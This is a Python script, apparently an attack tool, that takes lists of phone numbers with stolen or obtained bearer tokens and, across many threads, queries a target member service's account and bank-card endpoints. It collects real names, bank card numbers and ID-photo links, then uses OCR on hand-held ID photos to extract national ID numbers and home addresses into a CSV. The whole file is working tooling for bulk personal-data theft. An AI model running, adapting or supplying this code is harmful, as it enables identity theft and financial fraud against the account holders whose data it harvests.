#!/usr/bin/env python3
"""Member PII completion: token list -> account/info + bankcard/list -> CSV, optional hand-held ID OCR.

Usage:
  MEMBER_BASE=https://target python3 member_pii_harvest.py tokens.jsonl out.csv [--ocr]

tokens.jsonl: one {"phone": "...", "token": "..."} per line.
--ocr additionally downloads hand_hold_pic, runs tesseract chi_sim+eng,
and appends id_card (ISO 7064 checked) + address to the same CSV.
"""
import json, csv, os, re, sys, subprocess, threading, queue
import requests

B = os.environ.get('MEMBER_BASE', '').rstrip('/')
if not B:
    sys.exit('set MEMBER_BASE')
TOKENS = sys.argv[1]
OUT = sys.argv[2]
DO_OCR = '--ocr' in sys.argv
NW = 6

rows = []
lock = threading.Lock()
items = [json.loads(l) for l in open(TOKENS, encoding='utf-8', errors='replace') if l.strip()]
print('tokens', len(items), flush=True)

def probe(it):
    ph, tok = it['phone'], it['token']
    s = requests.Session()
    H = {'Authorization': 'Bearer ' + tok, 'Content-Type': 'application/json'}
    rec = {'phone': ph, 'user_id': '', 'name': '', 'auth_status': '', 'hand_hold_pic': '', 'banks': '',
           'id_card': '', 'address': ''}
    try:
        j = s.post(B + '/api/account/info', json={}, headers=H, timeout=8).json()
        if j.get('status') != 0:
            return None
        d = j.get('data') or {}
        rec.update(user_id=d.get('user_id'), name=d.get('real_name'), auth_status=d.get('auth_status'),
                   hand_hold_pic=d.get('hand_hold_pic') or d.get('card_front') or '')
    except Exception:
        return None
    try:
        j2 = s.post(B + '/api/bankcard/list', json={'page': 1, 'page_size': 20}, headers=H, timeout=8).json()
        banks = []
        for b in (j2.get('data') or {}).get('items', []) or []:
            banks.append('|'.join(str(x) for x in (b.get('bank'), b.get('account_bank'), b.get('card_num'))))
        rec['banks'] = ' ;; '.join(banks)
    except Exception:
        pass
    return rec

q = queue.Queue()
for it in items:
    q.put(it)

def worker():
    while True:
        try:
            it = q.get_nowait()
        except queue.Empty:
            return
        r = probe(it)
        if r:
            with lock:
                rows.append(r)

ths = [threading.Thread(target=worker) for _ in range(NW)]
for t in ths:
    t.start()
for t in ths:
    t.join()
print('rows', len(rows), flush=True)

def idcheck(idc):
    try:
        w = [7, 9, 10, 5, 8, 4, 2, 1, 6, 3, 7, 9, 10, 5, 8, 4, 2]
        m = '10X98765432'
        return m[sum(int(idc[i]) * w[i] for i in range(17)) % 11] == idc[17].upper()
    except Exception:
        return False

if DO_OCR:
    todo = [r for r in rows if r.get('hand_hold_pic')]
    print('ocr', len(todo), flush=True)
    oq = queue.Queue()
    for r in todo:
        oq.put(r)

    def ocr_worker(wid):
        s = requests.Session()
        while True:
            try:
                r = oq.get_nowait()
            except queue.Empty:
                return
            try:
                data = s.get(r['hand_hold_pic'], timeout=12).content
                p = f'/tmp/hh_{wid}.jpg'
                open(p, 'wb').write(data)
                out = subprocess.run(['tesseract', p, 'stdout', '-l', 'chi_sim+eng'],
                                     capture_output=True, text=True, timeout=60).stdout
                ids = [i for i in re.findall(r'\d{17}[\dXx]', out.replace(' ', '')) if idcheck(i)]
                if ids:
                    r['id_card'] = ids[0]
                m = re.search(r'([\u4e00-\u9fa5]{2,10}[省市县区镇乡村组\d号-]{4,40})', out.replace('\n', ' '))
                if m:
                    r['address'] = m.group(1)
            except Exception:
                pass

    ots = [threading.Thread(target=ocr_worker, args=(i,)) for i in range(4)]
    for t in ots:
        t.start()
    for t in ots:
        t.join()

with open(OUT, 'w', newline='', encoding='utf-8-sig') as f:
    w = csv.DictWriter(f, fieldnames=['phone', 'user_id', 'name', 'auth_status', 'id_card', 'address', 'banks', 'hand_hold_pic'])
    w.writeheader()
    for r in rows:
        w.writerow(r)
print('saved', OUT, 'ids', sum(1 for r in rows if r['id_card']), 'banks', sum(1 for r in rows if r['banks']), flush=True)
